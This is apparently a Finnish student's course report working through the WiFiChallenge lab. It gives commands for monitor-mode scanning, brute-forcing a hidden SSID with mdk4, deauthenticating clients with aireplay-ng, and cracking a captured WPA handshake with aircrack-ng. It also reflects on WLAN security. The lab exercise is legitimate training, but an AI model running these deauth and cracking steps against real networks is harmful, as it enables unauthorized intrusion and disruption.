# h6 Wifi
- Kurssi: Verkkoon tunkeutuminen ja tiedustelu (Karvinen 2026)
- Opettaja: Tero Karvinen & Lari Iso-Anttila
- Raportin kirjoittaja: Vili Virtanen
## a) Tutustu wifi challenge lab 2.1 harjoitus ympäristöön

### Introduction
_00. What is the contents of the file /root/flag.txt on the VM?_

Aloitin tehtävän nopeuttamalla omaa toimintaani korottamalla ittelleni sudo-oikeudet käyttämällä komentoa ```sudo su```. Tämän jälkeen lähdin suuntaamaan laitteen _etc_-kansioon, mutta huomasinkin näppäimistön olevan englanninkielisessä layoutissa. Vaihdoin näppäimistön suomalaiseen asetelmaan komennolla ```setxkbmap fi``` ja suuntasin _etc_-hakemistoon komennolla ```cd etc``` ja tarkistin kansion sisällön ```ls```-komennolla ja halutun ensimmäisen lipun ```cat flag.txt```-komennolla.

<img width="725" height="202" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_18_19_34" src="https://github.com/user-attachments/assets/9ff1045b-c506-45d9-b771-91b580309c59" />

### Recon-01
_01. What is the channel that the wifi-global Access Point is currently using?_

Siirrytään tutkimaan kohdettamme. Aloitetaan tarkistamalla ip-osoitteet tähän asti tutuksi tulleella ```ip a```-komennolla.

<img width="804" height="791" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_18_37_26" src="https://github.com/user-attachments/assets/0c090859-d7d6-46bf-887d-0b792ed10a6d" />

Kaikki WLAN yhteytemme näyttävät olevan pois päältä ja virtuaalikoneessa näyttää olevan useampi langaton verkkokortti. Tarkistetaan viel käytössämme olevat verkkorajapinnat komennolla ```iw dev```. 

<img width="830" height="638" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_21_18_41" src="https://github.com/user-attachments/assets/c766e572-cc1a-4136-bf57-abfa3ddb024e" />

Ahaa, yksi verkkokorteistamme näyttäisi olevan päällä ja antavan signaalia! Kokeillaan laittaa päälle luentomateriaaleista tuttu _airmon-ng_-ohjelma:

```
sudo airmon-ng start wlan0
```

<img width="852" height="524" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_20_35_30" src="https://github.com/user-attachments/assets/12b8498b-cda3-4e99-b4c0-0990ae7b62ba" />

Monitoroinnin käynnistettyä tutkitaan nyt kanavia, tarkentaen hakuumme wlan70, käyttäen komentoa:

```
airodump-ng wlan70
```

Komennon on hyvä antaa juosta hetken aikaa jotta tämä saa kerättyä kaikki pisteet.

<img width="875" height="527" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_21_00_01_1" src="https://github.com/user-attachments/assets/6bd5850f-9f9c-4dbc-9ee2-42eccd3fca43" />

Näemme WiFi-Globalin pyörivän portissa 44! 

### 02. What is the MAC of the wifi-IT client?
Tutkitaan seuraavaksi IT-clientin MAC-osoitetta! Laitetaan jälleen tutkinta käyntiin käyttäen komentoa 
```
airodump-ng wlan0mon -w scan --manufacturer
```

<img width="893" height="678" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_21_28_58" src="https://github.com/user-attachments/assets/1df55eb2-92ca-4cba-8275-56da1f9a55c0" />

Näemmekin heti tuloksissa wifi-IT! 

<img width="893" height="315" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_21_28_58" src="https://github.com/user-attachments/assets/d42f76e4-d66c-4a4a-856f-c682555fbc77" />

Verrataampas tämän BSSID alla näkyviin kanaviin, ja löydämmekin pian kyseisen verkon!

<img width="869" height="329" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_21_31_44" src="https://github.com/user-attachments/assets/9b0ac485-fa30-4b97-b836-655d98e59c2e" />

Näemme MAC-osoitteen olevan _10:F9:6F:AC:53:52_!

### 03. What is the probe of 78:C1:A7:BF:72:46?
Löydämme kyseisen osoitteen helpoiten vilkaisemalla jo aiemmin kaappaamiamme tuloksiamme:

<img width="955" height="123" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_21_35_47" src="https://github.com/user-attachments/assets/7a02246a-056e-4af2-a2d0-2f972eb3ad23" />

Osoitteen probe on _wifi-offices_.

### What is the ESSID of the hidden AP (mac F0:9F:C2:6A:88:26)?
Löydämme kyseisen MAC-osoitteen jo aiemmista tehtävistä, ja näemme tämän olevan pituudeltaan 9-merkkiä.

<img width="823" height="318" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_22_19_12" src="https://github.com/user-attachments/assets/b27998fd-d3b0-4b77-9fe1-e572db0fec38" />

Tarkistamalla vihjeen näemme, että joudumme murtamaan tiedon brute force-taktiikalla. Aloitetaan lataamalla _rockyou.txt_ tiedosto:

```
wget https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt
```

Näemme edeltävistä ESSID-nimistä näiden alkavan _wifi-_ merkillä, joten lisätään lataamaamme _rockyou.txt_-tiedostoon kaikkiin salasanoihin wifi-alkuliite. Tämä onnistuu komennolla:

```
cat ~/rockyou.txt | awk '{print "wifi-" $1}' > ~/wifi-rockyou.txt
```

Ajetaan sanalistamme mdk4-työkalun avulla:

```
mdk4 wlan0mon p -t F0:9F:C2:6A:88:26 -f ~/wifi-rockyou.txt
```

Komennon rakenne:
- p asettaa komennon tilaan jossa se ei pyri murtamaan salasanaa vaan selvittämään tukiaseman nimen.
- t lähettää pyynnöt antamallemme tukiasemalle.
- f lukee sanat antamastamme listasta.

<img width="862" height="221" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_22_31_14" src="https://github.com/user-attachments/assets/d5b0433e-5a6e-43d1-be07-caa67584331c" />

Onnistunut kysely! Vastaus on _wifi-free_.

### 05. What is the flag in the hidden AP router behind default credentials? 
Yritin alunperin tehtävässä päästä käsiksi managed-rajapintojen kautta verkkoon, käyttäen wlan0 rajapintaa, mutta laitteisto kiukutteli väittäen ettei tätä ole. Yritin samaa uudelleen wlan1 ja wlan2 rajapinnoissa, mutta en saanut minkäänlaisia tuloksia joten luovutin ja siirryin läpikävelyn pariin. Tämä suositteli luomaan _free.conf_- tiedoston ja antamaan tälle sisällöksi:
```
network={
	ssid="$ESSID"
	key_mgmt=NONE
	scan_ssid=1
}
```

Tämän jälkeen annamme terminaalissa komennon ```wpa_supplicant -Dnl80211 -iwlan2 -c free.conf``` ja avaamme uuden terminaalin jolle annamme root-oikeudet ja komennon ```dhclient wlan2 -v```. Tämän PITÄISI antaa meille IP osoitteen 192.168.16.1, mutta itse en saanut mitään...

<img width="741" height="425" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_23_43_49" src="https://github.com/user-attachments/assets/f05d84ef-d5f2-43cb-8e0a-7dfbd1f3f4dc" />

Tehtävä tuntui olevan hieman kirottu ja toimimaton...
### 6. What is the flag on the AP router of the wifi-guest network?

Löydämme helposti aiemmasta kaappauksestamme _wifi-quest_ verkon.

<img width="872" height="555" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_22_57_15" src="https://github.com/user-attachments/assets/b9bbcd43-09b8-4a22-8dd2-6503c1151b32" />

Skannataan tätä käyttäen komentoa:

```
airodump-ng -c 6 --bssid F0:9F:C2:71:22:10 -w guest wlan0mon
```
Annetaan tämän skannata hetki, jonka jälkeen Challenge lab suosittelee meitä käyttämään Wireshark tämän tutkimiseen. Avataan aiemmat tiedot Wiresharkissa komennolla:

```
wireshark guest-01.cap 
```

<img width="882" height="497" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_23_03_29" src="https://github.com/user-attachments/assets/cd24fd32-17c4-4093-a959-43537c51832b" />

Näemmekin paljon kutsuja osoitteeseen _192.168.10.1_. Kokeillaan avata tämä verkkoselaimellamme!

<img width="891" height="712" alt="VirtualBox_WiFiChallenge Lab v2 5 1_29_11_2026_23_25_16" src="https://github.com/user-attachments/assets/abff5eaa-2adc-41f3-97ac-aa5d71964f82" />

Hmmm, osoitteemme ei näytä toimivan... Wireshark näyttää kirjautumissivuston käyttäjänimeksi _"free1"_ ja salasanaksi _"Jylliq8UajZlfEK"_.

### 08. What is the wifi-mobile AP password?
Kaapataan jälleen näkyvät verkot komennolla:

```
airodump-ng wlan0mon
```

<img width="794" height="476" alt="VirtualBox_WiFiChallenge Lab v2 5 1_30_11_2026_00_35_27" src="https://github.com/user-attachments/assets/dba6ad85-d31e-4a9c-aaba-017ccb5143a8" />

Haluamamme _wifi_mobile_-verkko löytyy kanavalta 6. Suodatetaan liikennettä luentomateriaaleista löytyvällä komennolla:

```
airodump-ng -w wpa-psk wlan0mon -c 6
```

<img width="809" height="509" alt="VirtualBox_WiFiChallenge Lab v2 5 1_30_11_2026_00_38_08" src="https://github.com/user-attachments/assets/991233e4-9a54-4bf0-be71-dc3f4da3afca" />

Avataan toinen terminaali joka deauthentikoi edellisellä komennolla löydyttyä wifi-mobilen BSSID:tä.

```
sudo aireplay-ng -0 10 -a F0:9F:C2:71:22:12 wlan0mon
```
<img width="713" height="375" alt="VirtualBox_WiFiChallenge Lab v2 5 1_30_11_2026_00_38_32" src="https://github.com/user-attachments/assets/adf6c7d5-8271-487c-8481-6b220db7b858" />

Käyttämällä aiemmin lataamiamme rockyou-salasanojamme lähdetään murtamaan kaappaustietojamme. 

```
aircrack-ng wpa-psk-01.cap -w rockyou.txt
```

<img width="728" height="474" alt="VirtualBox_WiFiChallenge Lab v2 5 1_30_11_2026_00_39_29" src="https://github.com/user-attachments/assets/7573d9a0-f1ea-47fe-bced-875ed69a8840" />

Ja näin on salasanamme murrettu!
## b) Kirjoita raportti siitä mitä opit ja mitkä asia yllättivät sinut kun tutustuit harjoitukseen.
<img width="1210" height="861" alt="Näyttökuva 2026-11-30 004745" src="https://github.com/user-attachments/assets/29a1b8c0-9591-4330-9ba9-ddacb03ff38f" />

Oli erittäin mielenkiintoista päästä tutustumaan wifi-hyökkäyksiin ja nähdä kuinka helppoa tämä loppujen lopuksi on. Vaikka sanonkin tämän olevan "helppoa" olivat tehtävät silti hankalia ja erittäin aikaavieviä.

Itseäni yllätti varsinkin kuinka helppoa on selvittää verkkojen nimiä ja kuinka nämä ovat, aivan kuten Lari mainitsikin, paikallaan lähinnä osoittaakseen, että hyökkääjä on toiminut pahantahtoisisesti. 

Tehtävien parissa olisin kaivannut ehkä enemmän käsittelyä tunneilla, sillä asia tuntui kulkevan lähinnä muutamaa komentoa tutkimalla. Aihetta voisi mielestäni tutkia paljon laajemmin ja jäinkin kaipaamaan syventäviä opintoja, sillä aihe tuntuu mielenkiintoiselta ja vain yhden viikon käsittelyssä tuntuu, että ainakin itseltäni jäi paljon oppimatta.

## c) Miten suhtautumisesi WLanin turvallisuuteen muuttui sen jälkeen kun teit harjoitukset?
Harjoitukset herättivät itsessäni paljon ajatuksia, lähinnä liittyen WiFi-verkkojen turvallisuuteen. Tehtävissä painoittuivat varsinkin heikkojen salasanojen turvattomuus ja se kuinka helppoa verkosta tietoja on kerätä pelkästään tarkkailemalla verkkoliikennettä. 

Tehtävät painottivat varsinkin tietoturvan heikointa lenkkiä: käyttäjää.

Kaipaisin tosiaan tehtäviin liittyen enemmän käsittelyä, sillä aihe on mielenkiintoinen ja varsinkin omassa tapauksessani tehtävissä käytettävät käskyt ovat usein täysin uusia.
## Lähteet:
Karvinen 2026: Verkkoon tunkeutuminen ja tiedustelu. Luettavissa: https://terokarvinen.com/verkkoon-tunkeutuminen-ja-tiedustelu/ Luettu 29.11.2026

r4ulcl 2023: Walkthrough WiFiChallenge Lab v2.0 Luettavissa: https://r4ulcl.com/posts/walkthrough-wifichallenge-lab-2.0/ Luettu 29.11.2026

WiFi Challenge Lab: Challenges. Luettavissa: https://lab.wifichallenge.com/challenges Luettu 29.11.2026
